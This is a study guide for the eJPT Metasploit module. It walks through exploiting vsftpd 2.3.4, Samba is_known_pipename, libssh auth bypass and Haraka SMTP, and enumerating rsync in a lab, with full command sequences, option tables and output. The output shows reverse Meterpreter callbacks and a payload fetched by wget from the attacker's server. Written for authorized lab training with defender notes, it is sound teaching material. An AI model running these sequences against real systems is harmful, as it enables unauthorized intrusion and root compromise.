# eJPT Study Guide: Module 4.3.2 The Metasploit Framework, Part 2

Source: INE eJPT course, module "4.3.2 Host & Network Penetration
Testing: The Metasploit Framework (MSF) - Part 2".

Order of blocks follows the order of the course screenshots, pages 1 to 59.
Part 1 covered the framework itself: the database, workspaces, scanning,
search, and the first service exploits. This part starts where that ended.
It exploits four services, runs a full skill check, then spends most of its
pages on what happens after the shell: Meterpreter, privilege escalation,
credential theft, persistence, pivoting, and clearing tracks.

## 1. Module at a Glance

**Module name:** 4.3.2 Host and Network Penetration Testing: The
Metasploit Framework (MSF) - Part 2.

The course lists eight topics for the module pair: Introduction to The
Metasploit Framework, Metasploit Fundamentals, Information Gathering and
Enumeration With MSF, Vulnerability Scanning With MSF, Client-Side Attacks
With MSF, Host and Service Based Exploitation With MSF, Post Exploitation
With MSF, and Metasploit GUIs. Part 1 covered the first six. Part 2 covers
service exploitation in depth, all of post exploitation, and the GUI.

**Exam domains fed:**

- Host and Network Penetration Testing (35 percent): the home domain. Every
  block here is exploitation or post exploitation on a host.
- Host and Network Auditing (25 percent): the enumeration modules in the
  Windows and Linux post exploitation blocks are auditing tools. They read
  users, applications, patches, shares, and configuration.
- Assessment Methodologies (25 percent): the post exploitation phase model
  on page 14, and the order of operations in every scenario.

**What the exam expects from this module:** you can take a shell and turn it
into something useful. That means upgrading it to Meterpreter, enumerating
the host, escalating to SYSTEM or root, dumping credentials, keeping access,
reaching a second network, and covering the evidence. The exam does not ask
you to write an exploit. It asks which module does the job, which option
matters, and what the output proves.

**The 10 things to remember most:**

1. A command shell is not Meterpreter. `sessions -u <id>` or the
   `shell_to_meterpreter` post module upgrades it.
2. `check` runs the module's vulnerability test without firing the exploit.
   Use it whenever the module supports it.
3. `analyze` needs vulnerability rows. With an empty `vulns` table it finds
   nothing, and on some builds it crashes.
4. Meterpreter lives in memory inside a host process. `migrate` moves it to
   a process that will not exit under you.
5. `getsystem` fails when UAC filters the token. Bypass UAC first, then run
   `getsystem` again.
6. Impersonate-level tokens work on the local system only. Delegate-level
   tokens work on any system that trusts them.
7. Incognito is three commands: `load incognito`, `list_tokens -u`,
   `impersonate_token "DOMAIN\User"`.
8. Kiwi is Mimikatz inside Meterpreter. `creds_all` reads memory,
   `lsa_dump_sam` reads local hashes, `lsa_dump_secrets` reads LSA secrets.
9. Pass-the-hash puts the NTLM hash where the password goes, in `SMBPass`,
   in the form `LMhash:NThash`.
10. Pivoting needs two things: a route to the subnet (`autoroute`) and a way
    to reach the port (`portfwd` or a bind payload).

**Skill checklist (I can ...):**

- I can exploit vsftpd 2.3.4 and explain the backdoor.
- I can exploit Samba with `is_known_pipename` and read its two load lines.
- I can bypass libssh authentication with an auxiliary module.
- I can exploit Haraka SMTP and explain why the payload is fetched by wget.
- I can enumerate an rsync server and pull a module.
- I can exploit Roxy-WI and explain the loopback LHOST failure.
- I can list the six post exploitation techniques in order.
- I can read a Meterpreter session table and use `sessions -h`.
- I can navigate, search, download, and upload inside Meterpreter.
- I can upgrade a shell with `sessions -u`.
- I can run the Windows gather modules and read `loot`.
- I can bypass UAC with `bypassuac_injection` and fix a target mismatch.
- I can explain access token levels and the three impersonation privileges.
- I can impersonate a token with Incognito and dump hashes after migrating.
- I can run Mimikatz through Kiwi and read `creds_all`.
- I can pass the hash with psexec.
- I can install persistence on Windows and catch it with a handler.
- I can enable RDP, set a password, and connect with xfreerdp.
- I can capture keystrokes and clear the event log.
- I can pivot with autoroute, portfwd, and a bind payload.
- I can run the Linux gather modules and read their loot.
- I can escalate with chkrootkit and dump Linux hashes.
- I can add a Linux persistence account and an SSH key.

> **REMEMBER:** Every technique in this guide is for authorized labs and
> legal practice only. Use it on systems you own or have written
> permission to test.

## 2. Big Picture Map

Where this module sits in the attack flow:

```text
+-------------+   +-------------+   +-------------+
| 1 Exploit   |   | 2 Shell     |   | 3 Upgrade   |
| service     |   | cmd/unix    |   | meterpreter |
+-------------+   +-------------+   +----+--------+
                                         |
     +-----------------------------------+
     |
     v
+-------------+   +-------------+   +-------------+
| 4 Enumerate |   | 5 Escalate  |   | 6 Dump      |
| post mods   |   | UAC/root    |   | hashes      |
+-------------+   +-------------+   +----+--------+
                                         |
     +-----------------------------------+
     |
     v
+-------------+   +-------------+   +-------------+
| 7 Persist   |   | 8 Pivot     |   | 9 Clear     |
| service     |   | autoroute   |   | clearev     |
+-------------+   +-------------+   +-------------+
```

Steps 1 and 2 are the same work Part 1 ended with. Step 3 is the first new
skill: a raw shell is fragile, and Meterpreter gives you the commands the
rest of the module needs. Steps 4 to 6 are the core of post exploitation:
find out what you have, raise your privilege, and take the credentials.
Steps 7 to 9 are what you do with the access, and step 9 is the one most
people skip.

The phases and the MSF parts that serve them:

| Phase | MSF part | What you get |
|---|---|---|
| Exploit | exploit module plus payload | A session on the target |
| Upgrade | `sessions -u` | Meterpreter instead of a shell |
| Enumerate | post gather modules | Users, apps, patches, shares |
| Escalate | UAC bypass, token theft | SYSTEM or root |
| Dump | Kiwi, hashdump | Hashes and plaintext |
| Persist | persistence modules | Access that survives reboot |
| Pivot | autoroute, portfwd | A route into the next subnet |
| Clear | `clearev` | Fewer traces in the log |

**Where this module sits in the course.** Module 4.1.1 attacked Windows by
hand, 4.1.2 attacked Linux by hand, and 4.2 attacked the network between
hosts. Part 1 of this module did the same work through MSF. Part 2 is the
part that has no by-hand equivalent in the earlier modules: token theft,
Mimikatz, pass-the-hash, persistence, and pivoting. Those are the skills
that separate "I got a shell" from "I completed the engagement".

The module ends with Armitage, the old Java GUI for MSF. It is two pages and
mostly historical, but the exam can ask what it does.

## 3. Concept-by-Concept Guide

### 3.1 Exploiting FTP: The vsftpd 2.3.4 Backdoor

**In one line:** vsftpd 2.3.4 shipped with a backdoor that opens a root
shell on port 6200 when a username contains a smiley face.

**Theory in simple words.** FTP (File Transfer Protocol) uses TCP port 21
and moves files between a server and its clients. It is also the usual way
to push files into and out of a web server's directory. vsftpd is an FTP
server for Unix-like systems and is the default FTP server on Ubuntu,
CentOS, and Fedora.

vsftpd 2.3.4 is not vulnerable because of a coding mistake. In 2011 someone
uploaded a modified archive to the official download server. The archive
contained a backdoor added through a supply chain attack, which means the
attack was on the distribution channel, not on the software's own code.
Anyone who downloaded that archive during the window got the backdoor.

The backdoor works like this: if the username sent during login ends with
the two characters `:)`, the server forks a shell and binds it to TCP port
6200. No password is checked. The shell runs as the user the FTP service
runs as, which on most installs is root.

Analogy: a delivery van leaves the factory with an extra key taped under the
bumper. The lock is fine. The key was added before the van reached you.

**How it works:**

1. A scan shows port 21 open with the banner `vsftpd 2.3.4`.
2. `search vsftpd` finds `exploit/unix/ftp/vsftpd_234_backdoor`.
3. The module connects to port 21 and sends a username ending in `:)`.
4. The patched server starts a shell listener on port 6200.
5. The module connects to 6200 and hands you a command shell.
6. You upgrade that shell to Meterpreter, because a raw shell cannot run the
   post exploitation modules that need a Meterpreter session.

**Hands-on: read the database, then upgrade the shell.**

The capture on page 2 starts after the exploit. The session already exists,
so the first job is to confirm what the database knows about the host.

```text
msf5 > services

Services
========

host           port  proto  name  state  info
----           ----  -----  ----  -----  ----
192.209.183.3  21    tcp    ftp   open   vsftpd 2.3.4
```

Part by part:

- `services` reads the `services` table for the current workspace. It does
  not scan anything. It prints what an earlier scan or module stored.
- `host` is the address. `port` and `proto` are the socket. `name` is the
  service label MSF assigned. `state` is `open`. `info` is the version
  string, and that string is the whole finding.
- `vsftpd 2.3.4` in the `info` column is the answer to "which version is
  running". It is also the input to your module search.

Next, check whether anything has recorded a vulnerability for that host:

```text
msf5 > vulns

Vulnerabilities
===============

Timestamp  Host  Name  References
```

The table is empty. `vulns` lists rows written by scanners and by modules
that report a finding. Nothing has run against this host yet, so there is
nothing to list. An empty table here is not an error.

Then the command that turns those rows into exploit suggestions:

```text
msf5 > analyze
[*] Analyzing 192.209.183.3...
[-] Error while running command analyze:
undefined method `host' for nil:NilClass
```

`analyze` walks the hosts in the workspace and asks which exploit modules
match their services and vulnerabilities. Here it crashed. The error says
the code called a method named `host` on a nil object, which means the host
record it looked up came back empty. This is a bug in that MSF build, not a
finding about the target. The lesson is the order: `analyze` is only as good
as the data in `vulns`, and with no data it has nothing to work with.

Now the upgrade. The shell from the FTP backdoor is session 1.

```text
msf5 > use post/multi/manage/shell_to_meterpreter
msf5 post(multi/manage/shell_to_meterpreter) > set LHOST eth1
LHOST => 192.209.183.2
msf5 post(multi/manage/shell_to_meterpreter) > set SESSION 1
SESSION => 1
msf5 post(multi/manage/shell_to_meterpreter) > run
```

The module options from the capture:

| Option | Setting | Req | What it does |
|---|---|---|---|
| HANDLER | true | yes | Start a handler to catch the new session |
| LHOST | (blank) | no | Address the payload connects back to |
| LPORT | 4433 | yes | Port the payload connects back to |
| SESSION | (blank) | yes | The shell session to upgrade |

`set LHOST eth1` is worth a second look. You can give the option an
interface name instead of an address, and MSF resolves it to the address on
that interface. The reply `LHOST => 192.209.183.2` is the resolved address.
This is useful when the same lab gives you a different address each time.

Sample output:

```text
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.209.183.2:4433
[*] Sending stage (985320 bytes) to 192.209.183.3
[*] Meterpreter session 2 opened (192.209.183.2:4433 -> 192.209.183.3:46284)
[-] Error: Unable to execute the following command: "echo -n f0VMRgEBAQAA...
[-] Output: "[1] 23"
[*] Post module execution completed
```

How to read it:

- `Upgrading session ID: 1` confirms which shell it is working on.
- `Started reverse TCP handler` means a listener is waiting for the new
  payload to call back.
- `Sending stage (985320 bytes)` is the Meterpreter stage going to the
  target. The size is the Linux x86 stage for this build.
- `Meterpreter session 2 opened` is the success line. The arrow shows the
  direction: your 4433 to the target's 46284.
- The `[-] Error` line looks fatal and is not. The module uploads a base64
  blob and decodes it on the target. The decode step printed a job number
  (`[1] 23`) to stderr, and the module treated that as a failure. The
  session opened anyway, which is the proof that matters.

Then confirm what you have:

```text
msf5 post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Type         Information
  --  ----         -----------
  1   shell        cmd/unix
  2   meterpreter  x86/linux uid=0, gid=0, euid=0
```

The `Connection` column is dropped here to fit the page. Two sessions, one
shell and one Meterpreter, both on the same host. The
`Information` column for session 2 reads `uid=0, gid=0, euid=0, egid=0`,
which is the numeric way of saying root. `sysinfo` confirms the platform:

```text
meterpreter > sysinfo
Computer     : 192.209.183.3
OS           : Debian 9.5 (Linux 5.4.0-88-generic)
Architecture : x64
BuildTuple   : i486-linux-musl
Meterpreter  : x86/linux
```

`Architecture : x64` is the target's kernel. `Meterpreter : x86/linux` is
the payload you are running. They do not have to match: a 32-bit payload
runs fine on a 64-bit kernel, and the 32-bit stage is smaller and more
forgiving.

**Useful variations:**

- `set LPORT 443` when the target's firewall allows only common ports.
- `set HANDLER false` if you already have a `multi/handler` running on the
  same port. Two handlers on one port cannot both bind.
- `sessions -u 1` does the same upgrade in one command. It is covered in
  block 3.10.

**Common mistakes and fixes:**

- Reading the `[-] Error` line as a failed upgrade. Fix: look for the
  `Meterpreter session N opened` line. That line is the result.
- Setting `LHOST` to `127.0.0.1`. Fix: the target cannot reach your
  loopback. Use the interface that faces the target.
- Forgetting `set SESSION`. Fix: the module needs to know which shell to
  upgrade. With several sessions open, guessing is not an option.
- Expecting the FTP module to give Meterpreter directly. Fix: this module
  gives a command shell. The upgrade is a separate step.

**Worked example.** You scan a host and see port 21 with `vsftpd 2.3.4`.
You run the backdoor module, get a shell as root, and then run
`shell_to_meterpreter` with `LHOST eth1` and `SESSION 1`. Session 2 opens as
`x86/linux` with `uid=0`. You now have the full Meterpreter command set on a
host where the only finding was an outdated FTP server.

**Lab question angle:** "Which port does the vsftpd 2.3.4 backdoor listen
on?" Answer: 6200. "What triggers it?" Answer: a username ending in `:)`.
"What kind of attack put the backdoor there?" Answer: a supply chain attack
on the download archive.

**Why it works and how defenders stop it:** the backdoor is in the binary,
so no configuration change removes it. Defenders stop it by pinning package
versions, checking signatures against a known-good hash, and never trusting
a download just because it came from the vendor's domain. The wider lesson
is that a version number in a banner is a claim about code you have not
seen.

**Memory aid:** smiley face in, root shell out, port 6200.

### 3.2 Exploiting Samba: is_known_pipename

**In one line:** Samba lets a client upload a shared library to a writable
share, and this module makes the server load it, which runs your payload as
root.

**Theory in simple words.** SMB (Server Message Block) is the network file
sharing protocol that lets computers on a LAN share files and peripherals.
It uses TCP port 445. Originally it ran on top of NetBIOS on port 139, which
is why you still see both ports on old hosts. Samba is the Linux
implementation of SMB, and it is what lets Windows machines read shares on a
Linux server.

Samba 3.5.0 introduced a flaw that stayed in the code for years. A client
could upload a file to a writable share, then ask the server to load that
file as a library by naming it through a pipe path. The server resolved the
path and loaded the library, and the library's init function ran with the
privileges of the Samba service, which is root.

Analogy: a hotel lets guests leave parcels at the front desk. Someone works
out that if you label a parcel as staff equipment, the porter carries it
into the back office and plugs it in.

**How it works:**

1. A scan shows ports 139 and 445 with `Samba smbd 3.X - 4.X`.
2. `use exploit/linux/samba/is_known_pipename` loads the module.
3. With no payload set, it defaults to `cmd/unix/interact`, a plain command
   shell. That is the right choice here: the module's job is to get code
   running, not to be pretty.
4. `check` reads the Samba version and looks for a writable share.
5. The module uploads a `.so` file into that share's `tmp` directory.
6. It first tries to load the library through a pipe path. That attempt
   fails with `STATUS_OBJECT_NAME_NOT_FOUND`.
7. It retries with the plain server-side path. The library loads, and the
   payload connects back.
8. You get a command shell session.

**Hands-on: check, then exploit.**

The capture on page 4 shows the run against 192.18.76.3:

```text
msf5 exploit(linux/samba/is_known_pipename) > run

[*] 192.18.76.3:445 - Using location \\192.18.76.3\exploitable\tmp
    for the path
[*] 192.18.76.3:445 - Retrieving the remote path of the share 'exploitable'
[*] 192.18.76.3:445 - Share 'exploitable' has server-side path '/'
[*] 192.18.76.3:445 - Uploaded payload to
    \\192.18.76.3\exploitable\tmp\KATVxaCn.so
[*] 192.18.76.3:445 - Loading the payload from server-side path
    /tmp/KATVxaCn.so
[-] 192.18.76.3:445 - >> Failed to load STATUS_OBJECT_NAME_NOT_FOUND
[*] 192.18.76.3:445 - Loading the payload from server-side path
    /tmp/KATVxaCn.so
[+] 192.18.76.3:445 - Probe response indicates the interactive
    payload was loaded
[*] Found shell.
[*] Command shell session 1 opened (192.18.76.2:32857 -> 192.18.76.3:445)
```

Part by part:

- `Using location` names the UNC path the module will write to. A UNC path
  is the `\\server\share` form Windows uses.
- `Retrieving the remote path` and `Share ... has server-side path '/'` tell
  you where the share points on the server's disk. The share `exploitable`
  maps to `/`, so a file written to `\exploitable\tmp` lands in `/tmp`.
- `Uploaded payload to ...\KATVxaCn.so` is the write. The random name is
  generated per run.
- The first `Loading the payload` line is the pipe attempt. The `[-]` line
  under it is that attempt failing. This is expected, not fatal.
- The second `Loading the payload` line uses the plain path, and the `[+]`
  line confirms the payload ran.
- `Command shell session 1 opened` is the result. The arrow shows your
  source port 32857 to the target's 445.

The lab walkthrough on page 5 adds the `check` step:

```text
msf6 > use exploit/linux/samba/is_known_pipename
msf6 exploit(linux/samba/is_known_pipename) > set RHOST demo.ine.local
msf6 exploit(linux/samba/is_known_pipename) > check
[+] 192.16.166.3:445 - Samba version 4.1.17 found with writeable
    share 'exploitable'
[*] 192.16.166.3:445 - The target appears to be vulnerable.
```

`check` is the module's own test. It reads the version and probes for a
writable share, and it prints one of three verdicts: vulnerable, not
vulnerable, or unknown. It does not open a session. Running it first is
free evidence for your report.

Then the exploit, and the proof:

```text
msf6 exploit(linux/samba/is_known_pipename) > exploit
...
[*] Command shell session 1 opened (192.16.166.2:40081 -> 192.16.166.3:445)

id
uid=0(root) gid=0(root) groups=0(root)
```

`id` is the command that turns "I have a shell" into "I have root". Always
run it.

**Useful variations:**

- `set SMB_SHARE_NAME <name>` when you already know a writable share and
  want to skip the search.
- `set RHOSTS 10.0.0.0/24` to try every host in a range. The module is fast
  and safe to run across a subnet.
- After the shell, run `sessions -u 1` to get Meterpreter. The Samba module
  gives a shell, not a Meterpreter session.

**Common mistakes and fixes:**

- Treating `STATUS_OBJECT_NAME_NOT_FOUND` as the end of the run. Fix: it is
  the first of two load attempts. Read the next line.
- Running against Samba 4.6.4 or later and seeing nothing. Fix: the flaw was
  patched in 4.6.4, 4.5.10, and 4.4.14. The version in `check` tells you.
- Forgetting that the share must be writable. Fix: `check` reports the share
  name it found. If there is none, the module cannot write the library.
- Expecting the module to work over port 139 only. Fix: it uses 445. If only
  139 is open, this is not the right module.

**Worked example.** A scan shows 139 and 445 with Samba smbd 3.X - 4.X. You
run `check` and get "Samba version 4.1.17 found with writeable share
'exploitable'". You run the exploit, ignore the first failed load, and land
a command shell. `id` returns `uid=0(root)`. You upgrade to Meterpreter and
move on to enumeration.

**Lab question angle:** "Which share does the module need?" Answer: a
writable one, `exploitable` in this lab. "What is the payload type by
default?" Answer: `cmd/unix/interact`, a command shell. "Which line proves
success?" Answer: the `[+] Probe response indicates the interactive payload
was loaded` line, followed by the session line.

**Why it works and how defenders stop it:** the flaw is a path resolution
problem. The server trusts a path that came from the client and loads
whatever it points at. Defenders patch Samba, and they remove writable
shares from any server that does not need them. A share that nobody can
write to cannot be used to plant a library.

> **ADDED CONTEXT:** the slide says Samba 3.5.0 is vulnerable. That is the
> version where the flaw was introduced. The affected range runs from 3.5.0
> to 4.6.3, with fixes in 4.6.4, 4.5.10, and 4.4.14. The lab's 4.1.17 sits
> inside the range.

**Memory aid:** write a library, name it through a pipe, let root load it.

### 3.3 Exploiting SSH: The libssh Authentication Bypass

**In one line:** libssh 0.6.0 to 0.8.0 accepts a "you are already
authenticated" message from the client, so you can log in as any user
without a password.

**Theory in simple words.** SSH (Secure Shell) is the remote administration
protocol that replaced Telnet because it encrypts the whole session. It uses
TCP port 22 by default, and like any service it can be moved to another
port. libssh is a multiplatform C library that implements SSHv2 on both the
client and the server side. Many applications embed it instead of using
OpenSSH.

Versions 0.6.0 through 0.8.0 have an authentication bypass. During the
handshake the client is supposed to prove it knows a password or a key. The
vulnerable server accepts a `SSH2_MSG_USERAUTH_SUCCESS` message sent by the
client, which is the message the server is supposed to send. The client
simply tells the server "authentication succeeded" and the server believes
it.

Analogy: a bouncer who checks your ticket by asking you whether you have
one. Say yes and you are in.

**How it works:**

1. A scan shows port 22 open. The banner may contain `libssh`.
2. `use auxiliary/scanner/ssh/libssh_auth_bypass` loads the module. It is an
   auxiliary module, not an exploit module, because it abuses the protocol
   rather than a memory bug.
3. `CHECK_BANNER true` makes the module read the SSH banner and skip hosts
   that do not look like libssh.
4. `SPAWN_PTY true` asks the server for a pseudo-terminal. Without a PTY you
   get a shell with no prompt and no line editing, which is painful to use.
5. `CMD` optionally runs one command instead of opening a shell.
6. `run` performs the bypass and opens a command shell session.
7. `sessions` shows the session with the banner in the `Information` column.

**Hands-on: bypass the login and read the session table.**

The module options from the capture:

| Option | Setting | Req | What it does |
|---|---|---|---|
| CHECK_BANNER | true | no | Only proceed if the banner says libssh |
| CMD | (blank) | no | Run one command instead of a shell |
| RHOSTS | 192.40.32.3 | yes | Target address or range |
| RPORT | 22 | yes | Target port |
| SPAWN_PTY | false | no | Request a pseudo-terminal |
| THREADS | 1 | yes | Concurrent hosts |

Turn on the PTY and run:

```text
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > set SPAWN_PTY true
SPAWN_PTY => true
msf5 auxiliary(scanner/ssh/libssh_auth_bypass) > run
```

Sample output:

```text
[*] 192.40.32.3:22 - Attempting authentication bypass
[*] Command shell session 1 opened (192.40.32.2:35375 -> 192.40.32.3:22)
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

How to read it:

- `Attempting authentication bypass` is the module sending the false success
  message.
- `Command shell session 1 opened` is the result. Note the source port
  35375 and the destination 22. The session runs over the SSH port itself,
  not over a separate callback.
- `Scanned 1 of 1 hosts` and `Auxiliary module execution completed` are the
  scanner's normal closing lines. They appear because the module is filed as
  a scanner even though it produces a session.

The session table names the vulnerability for you:

```text
  Id  Type   Information
  --  ----   -----------
  1   shell  libssh Authentication Bypass Scanner
             (SSH-2.0-libssh_0.8.3)
```

`SSH-2.0-libssh_0.8.3` is the banner the target sent. That string is both
the proof of the version and the reason the module worked. If a question
asks which library and version, this line is the answer.

**Useful variations:**

- `set CMD "id"` to run a single command and exit. Good for a fast check
  across many hosts.
- `set RHOSTS 10.0.0.0/24` and `set THREADS 10` to sweep a subnet.
- `set CHECK_BANNER false` when the banner is hidden. The bypass still
  works, but you lose the pre-check.

**Common mistakes and fixes:**

- Looking for the module under `exploit/`. Fix: it lives under
  `auxiliary/scanner/ssh/`. Search for `libssh` instead of guessing the
  path.
- Leaving `SPAWN_PTY` at `false` and getting a shell that appears frozen.
  Fix: set it to `true` before running.
- Assuming the session is a Meterpreter session. Fix: it is a command shell.
  Upgrade it with `sessions -u 1` if you need Meterpreter.
- Running it against OpenSSH. Fix: OpenSSH does not use libssh. The banner
  check is what tells them apart.

**Worked example.** A host exposes port 22 with the banner
`SSH-2.0-libssh_0.8.3`. You load the auxiliary module, set `SPAWN_PTY true`,
and run it. A command shell opens over port 22 as the user the SSH service
runs as. `sessions` shows the banner in the `Information` column, which is
your evidence for the report.

**Lab question angle:** "Is `libssh_auth_bypass` an exploit or an auxiliary
module?" Answer: auxiliary. "Which option gives you an interactive shell?"
Answer: `SPAWN_PTY true`. "What does the `Information` column show?" Answer:
the SSH banner, including the libssh version.

**Why it works and how defenders stop it:** the server trusts a message that
only the server should send. The fix is a state check: the server must not
accept an authentication success message from the client. Defenders patch
libssh and, more generally, treat any library that parses a network protocol
as part of the attack surface, not as plumbing.

**Memory aid:** the client says "I am in" and the server agrees.

### 3.4 Exploiting SMTP: Haraka Command Injection

**In one line:** Haraka before 2.8.9 passes an attachment name to a shell
command, so a crafted email makes the server download and run your payload.

**Theory in simple words.** SMTP (Simple Mail Transfer Protocol) carries
email between servers. It uses TCP port 25 by default, and submission and
encrypted variants use 465 and 587. Haraka is an open-source, high
performance SMTP server written in Node.js. It handles attachments through a
plugin, and that plugin builds a shell command from the attachment's file
name. Versions before 2.8.9 do not escape the name, so a name containing
shell metacharacters becomes part of the command the server runs.

Analogy: a mail room that writes the parcel's label into a work order. Write
"also open the safe" on the label and the work order says to open the safe.

**How it works:**

1. A scan shows port 25 open with an SMTP banner.
2. `use exploit/linux/smtp/haraka` loads the module.
3. `SRVPORT 9898` sets the port of the exploit's own HTTP server. That
   server hands out the payload file.
4. `email_to` must be an address the server accepts. The lab uses
   `root@attackdefense.test`.
5. You choose the payload. The capture uses
   `linux/x64/meterpreter_reverse_http`, which is stageless: one file, no
   second download.
6. `rhost` is the target and `LHOST` is your address.
7. `exploit` starts an HTTP handler on 8080 and the payload server on 9898,
   then sends the mail.
8. The server runs the injected command, which calls `wget` against your
   payload URL.
9. The target downloads the payload, runs it, and the handler catches a
   Meterpreter session.

**Hands-on: read the options, then run it.**

The module options from the capture:

| Option | Setting | Req | What it does |
|---|---|---|---|
| SRVHOST | 0.0.0.0 | yes | Address the payload server binds to |
| SRVPORT | 9898 | yes | Port the payload server listens on |
| SSL | false | no | Use TLS on the payload server |
| URIPATH | (blank) | no | Fixed path, random by default |
| email_from | foo@example.com | yes | Sender address |
| email_to | root@attackdefense.test | yes | Recipient the server accepts |
| rhost | 192.86.51.3 | yes | Target server |
| rport | 25 | yes | Target port |

The payload options are separate, and the split matters:

| Option | Setting | Req | What it does |
|---|---|---|---|
| LHOST | (blank) | yes | Where the payload calls back |
| LPORT | 8080 | yes | Port the payload calls back to |
| LURI | (blank) | no | HTTP path for the callback |

`SRVPORT` and `LPORT` are two different servers. `SRVPORT 9898` serves the
payload file to the target. `LPORT 8080` is the handler that the running
payload connects back to. Mixing them up is the usual reason this module
appears to do nothing.

The command sequence from page 8:

```text
msfconsole -q
use exploit/linux/smtp/haraka
set SRVPORT 9898
set email_to root@attackdefense.test
set payload linux/x64/meterpreter_reverse_http
set rhost demo.ine.local
set LHOST 192.164.31.2
exploit
```

Sample output:

```text
[*] Started HTTP reverse handler on http://192.164.31.2:8080
[*] Exploiting...
[*] Using URL: http://192.164.31.2:9898/MJUuyQwp8x7xx
[*] Sending mail to target server...
[*] Client 192.164.31.3 (Wget/1.17.1 (Linux-gnu)) requested /MJUuyQwp8x7xx
[*] Sending payload to 192.164.31.3 (Wget/1.17.1 (Linux-gnu))
[*] http://192.164.31.2:8080 handling request from 192.164.31.3
[*] Attaching orphaned/stageless session...
[*] Meterpreter session 1 opened (192.164.31.2:8080 -> 192.164.31.3:35246)
```

How to read it:

- `Started HTTP reverse handler on ...:8080` is your listener. It speaks
  HTTP, not raw TCP, because the payload is an HTTP payload.
- `Using URL: http://...:9898/MJUuyQwp8x7xx` is the file the target will
  fetch. The random path is generated per run.
- `Client 192.164.31.3 (Wget/1.17.1 (Linux-gnu)) requested` is the proof
  that the injection worked. The target's own `wget` made the request. The
  user agent string names the tool and its version.
- `Sending payload to ...` is the file going out.
- The `handling request from ...` lines are the payload calling back. The
  long random path is the stageless session identifier.
- `Attaching orphaned/stageless session` is normal for a stageless payload.
  There is no separate stage to match, so the handler attaches the
  connection it just received.
- `Meterpreter session 1 opened` is the result.

**The annotation on page 8.** The slide carries a red note from the
instructor: `why not reverse_tcp payload?` The answer is in the delivery
path. The injection gives you a command line on the target, and the simplest
reliable command is a download. A stageless HTTP payload is one file that
`wget` can fetch in a single request, and the callback uses the same
protocol as the download, so it looks like ordinary web traffic. A staged
`reverse_tcp` payload would need the stager to survive the same command
line and then pull a second file over raw TCP. Both can work. The HTTP
choice is the more reliable one here, and the `Wget/1.17.1` line in the
output shows the target did the fetching.

**Useful variations:**

- `set URIPATH /update` to use a fixed path instead of a random one. Useful
  when a proxy allowlist is in the way.
- `set SSL true` to serve the payload over HTTPS.
- `set email_from admin@target.domain` to make the message look internal.
- `set payload linux/x64/meterpreter_reverse_https` when only 443 is
  allowed out.

**Common mistakes and fixes:**

- Setting `LPORT` to 9898 and `SRVPORT` to 8080. Fix: `SRVPORT` serves the
  file, `LPORT` catches the callback. Keep them distinct.
- Using an `email_to` the server rejects. Fix: the module needs a valid
  local recipient. The lab provides one.
- Setting `LHOST` to an address the target cannot route to. Fix: use the
  interface that faces the target.
- Reading `Attaching orphaned/stageless session` as an error. Fix: it is the
  normal handshake for a stageless payload.

**Worked example.** A scan shows port 25. You load the Haraka module, set
`SRVPORT 9898`, `email_to root@attackdefense.test`, the HTTP stageless
payload, `rhost demo.ine.local`, and `LHOST 192.164.31.2`. The run starts a
handler on 8080, serves the file from 9898, and the target's wget fetches
it. Session 1 opens as Meterpreter. The `Wget/1.17.1` line is your evidence
that the command injection fired.

**Lab question angle:** "Which port serves the payload?" Answer: `SRVPORT`,
9898 in the capture. "Which port catches the session?" Answer: `LPORT`, 8080
for the HTTP payload. "What proves the injection worked?" Answer: the target
requesting the payload URL with its own wget.

**Why it works and how defenders stop it:** the plugin builds a command
string from untrusted input. The fix is to pass arguments as an array
instead of building a string, and to validate the file name. Defenders patch
Haraka, and they restrict outbound traffic from a mail server, because a
mail server has no business making arbitrary HTTP requests.

**Memory aid:** the attachment name is a command line, and wget does the
delivery.

### 3.5 Skill Check CTF 2, Part 1: Enumerating rsync

**In one line:** rsync on port 873 publishes module names to anyone who
asks, and one module name here is the first flag.

**Theory in simple words.** rsync is a file synchronisation tool. It can run
as a daemon on TCP port 873 and publish named modules, which are directories
it is willing to share. Listing the modules needs no password by default.
Each module can have its own authentication, but many do not.

The lab is a two-host skill check called ProtonX. `target1.ine.local` runs
rsync. `target2.ine.local` runs a web application. There are four flags. The
brief says solutions are not provided, so the value here is the method, not
the answer.

Analogy: a warehouse with a list of loading bays taped to the front door.
The list is free. Walking into a bay is a separate question.

**How it works:**

1. A full-port scan finds 873 open with the rsync service.
2. Connecting with netcat shows the rsync daemon banner.
3. `rsync host::` lists the module names.
4. One module name carries the first flag in its description field.
5. `rsync -av host::module/ local/` copies the module's contents down.
6. The files inside carry the second flag.

**Hands-on: banner, module list, then pull the files.**

The scan:

```text
root@INE:~# nmap -Pn -sS -p- -A target1.ine.local
...
PORT    STATE SERVICE VERSION
873/tcp open  rsync   (protocol version 31)
```

`-p-` scans all 65535 ports, `-sS` is a SYN scan, `-A` turns on version
detection and the default scripts. The result is one open port. On a
single-service host, that is the whole attack surface.

The banner:

```text
root@INE:~# nc target1.ine.local 873
@RSYNCD: 31.0 sha512 sha256 sha1 md5 md4

@ERROR: protocol startup error
```

Part by part:

- `@RSYNCD: 31.0` is the protocol version. 31 is the version rsync 3.x
  speaks.
- `sha512 sha256 sha1 md5 md4` is the list of checksum algorithms the daemon
  supports. A modern daemon lists the strong ones first.
- `@ERROR: protocol startup error` appears because netcat sent nothing back.
  The daemon expects an rsync handshake, not an idle connection. The banner
  arrived before the error, which is all you needed.

The module list:

```text
root@INE:~# rsync target1.ine.local::
backupwscohen    FLAG1_cdbf959ea9af4e0e957981bf24cc5fc3
```

The double colon is the syntax for "talk to the daemon, not over SSH". A
single colon would mean rsync over SSH. The output is one module name,
`backupwscohen`, and its comment field, which the administrator filled in
with the flag. That is flag 1.

The Metasploit route, for comparison:

```text
msf6 > use auxiliary/scanner/rsync/modules_list
msf6 auxiliary(scanner/rsync/modules_list) > run
[*] target1.ine.local:873 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

The module found nothing. The options table explains why it has a
`TEST_AUTHENTICATION` setting, and turning it off with verbose output shows
the module's own diagnosis:

```text
msf6 auxiliary(scanner/rsync/modules_list) > set TEST_AUTHENTICATION false
msf6 auxiliary(scanner/rsync/modules_list) > set VERBOSE true
msf6 auxiliary(scanner/rsync/modules_list) > run
[-] 192.210.62.3:873 - no rsync negotiation found
